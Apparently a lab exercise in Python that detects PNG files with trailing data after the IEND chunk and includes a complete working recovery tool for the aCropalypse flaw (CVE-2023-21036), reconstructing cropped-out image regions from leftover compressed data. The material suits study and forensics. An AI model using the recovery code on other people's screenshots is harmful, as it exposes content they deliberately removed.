"""Lab 01-03 (Part B): PNG chunk auditing and raw DEFLATE bitstream resynchronization."""

from __future__ import annotations

import math
import struct
import zlib

import numpy as np
from PIL import Image

PNG_SIG = b"\x89PNG\r\n\x1a\n"


def _parse_ihdr(png_bytes: bytes) -> tuple[int, int, int, int]:
    """Return (width, height, bit_depth, color_type) from first PNG IHDR chunk."""
    if not png_bytes.startswith(PNG_SIG):
        raise ValueError("Invalid PNG signature")
    pos = 8
    while pos + 12 <= len(png_bytes):
        clen = struct.unpack(">I", png_bytes[pos : pos + 4])[0]
        ctype = png_bytes[pos + 4 : pos + 8]
        if ctype == b"IHDR" and clen >= 13:
            w, h, depth, color_type = struct.unpack(">IIBB", png_bytes[pos + 8 : pos + 18])
            return w, h, depth, color_type
        pos += 12 + clen
    raise ValueError("Missing IHDR chunk")


def audit_png_trailing(png_bytes: bytes) -> dict:
    """Inspect a PNG byte stream for non-empty trailing data after the first IEND chunk."""
    if not png_bytes.startswith(PNG_SIG):
        return {"valid_png": False, "error": "Invalid PNG signature"}

    pos = 8
    chunks: list[dict] = []
    iend_end = None
    while pos + 12 <= len(png_bytes):
        clen = struct.unpack(">I", png_bytes[pos : pos + 4])[0]
        ctype = png_bytes[pos + 4 : pos + 8]
        chunk_end = pos + 12 + clen
        if chunk_end > len(png_bytes):
            break
        chunks.append({"type": ctype.decode("latin1", errors="replace"), "offset": pos, "length": clen})
        if ctype == b"IEND":
            iend_end = chunk_end
            break
        pos = chunk_end

    if iend_end is None:
        return {"valid_png": False, "error": "Missing IEND chunk"}

    trailer = png_bytes[iend_end:]
    intact_trailing_idats = _locate_intact_idats(trailer)
    w, h, depth, color_type = _parse_ihdr(png_bytes)

    return {
        "valid_png": True,
        "cropped_dimensions": [w, h],
        "bit_depth": depth,
        "color_type": color_type,
        "iend_end_offset": iend_end,
        "total_bytes": len(png_bytes),
        "trailing_bytes": len(trailer),
        "is_vulnerable": len(trailer) > 0,
        "trailing_idat_chunks": len(intact_trailing_idats),
        "chunks": chunks,
    }


def _locate_intact_idats(trailer: bytes) -> list[tuple[int, int, bytes]]:
    """Locate intact CRC-verified IDAT chunks inside trailer: list of (chunk_start, chunk_end, payload)."""
    found: list[tuple[int, int, bytes]] = []
    idx = 0
    while True:
        pos = trailer.find(b"IDAT", idx)
        if pos == -1:
            break
        if pos >= 4:
            chunk_start = pos - 4
            clen = struct.unpack(">I", trailer[chunk_start:pos])[0]
            data_start = pos + 4
            data_end = data_start + clen
            crc_end = data_end + 4
            if clen <= len(trailer) and crc_end <= len(trailer):
                payload = trailer[data_start:data_end]
                expected_crc = struct.unpack(">I", trailer[data_end:crc_end])[0]
                actual_crc = zlib.crc32(b"IDAT" + payload) & 0xFFFFFFFF
                if expected_crc == actual_crc:
                    found.append((chunk_start, crc_end, payload))
                    idx = crc_end
                    continue
        idx = pos + 4
    return found


def _extract_trailing_deflate_streams(trailer: bytes) -> list[bytes]:
    """Build candidate raw DEFLATE byte sequences from trailing IDAT fragments."""
    intact = _locate_intact_idats(trailer)
    streams: list[bytes] = []

    if intact:
        # 1. Split prefix payload (remaining tail of the truncated IDAT chunk before first intact IDAT)
        # Layout before first intact IDAT: [...split_idat_payload...][4B CRC of split IDAT][4B len of next IDAT]
        first_chunk_start = intact[0][0]
        split_tail = trailer[: max(0, first_chunk_start - 4)] if first_chunk_start >= 4 else b""
        intact_concat = b"".join(payload for _, _, payload in intact)
        if split_tail:
            streams.append(split_tail + intact_concat)
        streams.append(intact_concat)
    elif len(trailer) > 12:
        # Single large IDAT truncated in-place: strip final IEND (12B) and 4B zlib/IDAT CRC tail
        iend_idx = trailer.rfind(b"IEND")
        end_cut = (iend_idx - 4) if iend_idx >= 4 else len(trailer)
        streams.append(trailer[: max(0, end_cut - 4)])

    return [s for s in streams if len(s) >= 8]


def _bit_shift_stream(data: bytes, bit_shift: int) -> bytes:
    """Shift an LSB-first DEFLATE byte stream right by `bit_shift` (0..7) bits."""
    if bit_shift == 0:
        return data
    arr = np.frombuffer(data, dtype=np.uint8)
    shifted = (arr[:-1] >> bit_shift) | ((arr[1:] << (8 - bit_shift)) & 0xFF)
    return shifted.astype(np.uint8).tobytes()


def _resync_deflate_tail(raw_stream: bytes, max_expected_out: int) -> tuple[bytes, tuple[int, int]] | None:
    """Scan bit offsets in raw_stream for the longest valid DEFLATE tail finishing at eof=True."""
    zdict = b"\x80" * 32768
    best_out: bytes | None = None
    best_loc: tuple[int, int] = (0, 0)

    shifted_views = [memoryview(_bit_shift_stream(raw_stream, s)) for s in range(8)]
    n_bytes = len(raw_stream)

    for byte_pos in range(n_bytes - 6):
        # Once we already found a valid resync block at an earlier byte offset,
        # any block starting later yields a shorter tail; return immediately after checking all 8 bits of this byte.
        if best_out is not None:
            return best_out, best_loc

        for bit_shift in range(8):
            s_view = shifted_views[bit_shift]
            if byte_pos >= len(s_view) - 6:
                continue
            b0 = s_view[byte_pos]
            low3 = b0 & 0x07
            if low3 not in (2, 3, 4, 5):
                continue

            # Fast 64-byte probe avoids allocating/copying full tail on false headers
            dec = zlib.decompressobj(wbits=-15, zdict=zdict)
            probe_end = min(len(s_view), byte_pos + 64)
            try:
                out_head = dec.decompress(s_view[byte_pos:probe_end])
                if not dec.eof:
                    out_rest = dec.decompress(s_view[probe_end:])
                    out = out_head + out_rest + dec.flush()
                    total_unused = len(dec.unused_data)
                else:
                    out = out_head + dec.flush()
                    total_unused = len(dec.unused_data) + (len(s_view) - probe_end)
            except zlib.error:
                continue

            # Genuine zlib tail must finish cleanly (eof=True) right at the 4-byte Adler-32 trailer!
            if not dec.eof or not (4 <= total_unused <= 32):
                continue
            if len(out) > max_expected_out or len(out) < 1921:
                continue

            if best_out is None or len(out) > len(best_out):
                best_out = out
                best_loc = (byte_pos, bit_shift)

    if best_out is None:
        return None
    return best_out, best_loc


def _paeth_predictor(a: np.ndarray, b: np.ndarray, c: np.ndarray) -> np.ndarray:
    p = a.astype(np.int32) + b.astype(np.int32) - c.astype(np.int32)
    pa = np.abs(p - a)
    pb = np.abs(p - b)
    pc = np.abs(p - c)
    return np.where((pa <= pb) & (pa <= pc), a, np.where(pb <= pc, b, c)).astype(np.uint8)


def _unfilter_png_scanlines(raw_buf: np.ndarray, width: int, height: int, channels: int = 3) -> np.ndarray:
    """Reconstruct RGB image from uncompressed PNG scanline buffer (with partial missing top filled)."""
    row_bytes = width * channels
    img = np.zeros((height, width, channels), dtype=np.uint8)
    prev_row = np.full(row_bytes, 128, dtype=np.uint8)

    for y in range(height):
        ftype = int(raw_buf[y, 0])
        filt = raw_buf[y, 1:].copy()
        recon = np.empty(row_bytes, dtype=np.uint8)

        if ftype == 0:  # None
            recon = filt
        elif ftype == 1:  # Sub
            for x in range(row_bytes):
                left = int(recon[x - channels]) if x >= channels else 0
                recon[x] = (int(filt[x]) + left) & 0xFF
        elif ftype == 2:  # Up
            recon = ((filt.astype(np.int32) + prev_row.astype(np.int32)) & 0xFF).astype(np.uint8)
        elif ftype == 3:  # Average
            for x in range(row_bytes):
                left = int(recon[x - channels]) if x >= channels else 0
                up = int(prev_row[x])
                recon[x] = (int(filt[x]) + ((left + up) // 2)) & 0xFF
        elif ftype == 4:  # Paeth
            for x in range(row_bytes):
                a = int(recon[x - channels]) if x >= channels else 0
                b = int(prev_row[x])
                c = int(prev_row[x - channels]) if x >= channels else 0
                p = a + b - c
                pa, pb, pc = abs(p - a), abs(p - b), abs(p - c)
                pr = a if (pa <= pb and pa <= pc) else (b if pb <= pc else c)
                recon[x] = (int(filt[x]) + pr) & 0xFF
        else:
            # Unknown/corrupted filter byte in partially overwritten boundary row -> assume None
            recon = filt

        img[y] = recon.reshape(width, channels)
        prev_row = recon

    return img


def recover_acropalypse(
    png_bytes: bytes,
    orig_width: int | None = None,
    orig_height: int = 480,
    channels: int = 3,
) -> tuple[np.ndarray, dict]:
    """Recover cropped-out bottom regions from a PNG containing trailing CVE-2023-21036 data."""
    audit = audit_png_trailing(png_bytes)
    if not audit.get("valid_png"):
        raise ValueError(audit.get("error", "Invalid PNG"))

    w_crop, h_crop = audit["cropped_dimensions"]
    width = int(orig_width) if orig_width is not None else int(w_crop)

    iend_end = audit["iend_end_offset"]
    trailer = png_bytes[iend_end:]
    if not trailer:
        raise ValueError("No trailing bytes past IEND; PNG is properly truncated.")

    stride = 1 + width * channels
    total_uncompressed = orig_height * stride

    candidate_streams = _extract_trailing_deflate_streams(trailer)
    best_tail = b""
    best_loc = (0, 0)
    for stream in candidate_streams:
        res = _resync_deflate_tail(stream, max_expected_out=total_uncompressed)
        if res is not None:
            tail, loc = res
            if len(tail) > len(best_tail):
                best_tail = tail
                best_loc = loc

    if not best_tail:
        raise RuntimeError("Could not resynchronize a valid DEFLATE tail block from trailing bytes.")

    # Align decompressed tail to the exact bottom of the original uncompressed scanline buffer
    buf = np.full(total_uncompressed, 128, dtype=np.uint8)
    start_byte = total_uncompressed - len(best_tail)
    buf[start_byte:] = np.frombuffer(best_tail, dtype=np.uint8)

    raw_2d = buf.reshape(orig_height, stride)
    recovered_rgb = _unfilter_png_scanlines(raw_2d, width=width, height=orig_height, channels=channels)

    # Also copy the intact visible top portion from the cropped PNG itself for complete composite!
    try:
        import io
        with Image.open(io.BytesIO(png_bytes[:iend_end])) as top_im:
            top_arr = np.asarray(top_im.convert("RGB"), dtype=np.uint8)
            ch_h = min(top_arr.shape[0], orig_height)
            ch_w = min(top_arr.shape[1], width)
            recovered_rgb[:ch_h, :ch_w] = top_arr[:ch_h, :ch_w]
    except Exception:
        pass

    start_row = int(math.ceil(start_byte / stride))
    recovered_rows = max(0, orig_height - start_row)
    stats = {
        "trailing_bytes": len(trailer),
        "decompressed_bytes": len(best_tail),
        "resync_byte_offset": best_loc[0],
        "resync_bit_shift": best_loc[1],
        "start_recovered_row": start_row,
        "recovered_rows": recovered_rows,
        "total_rows": orig_height,
        "recovery_pct": round((recovered_rows / max(orig_height, 1)) * 100.0, 2),
    }
    return recovered_rgb, stats
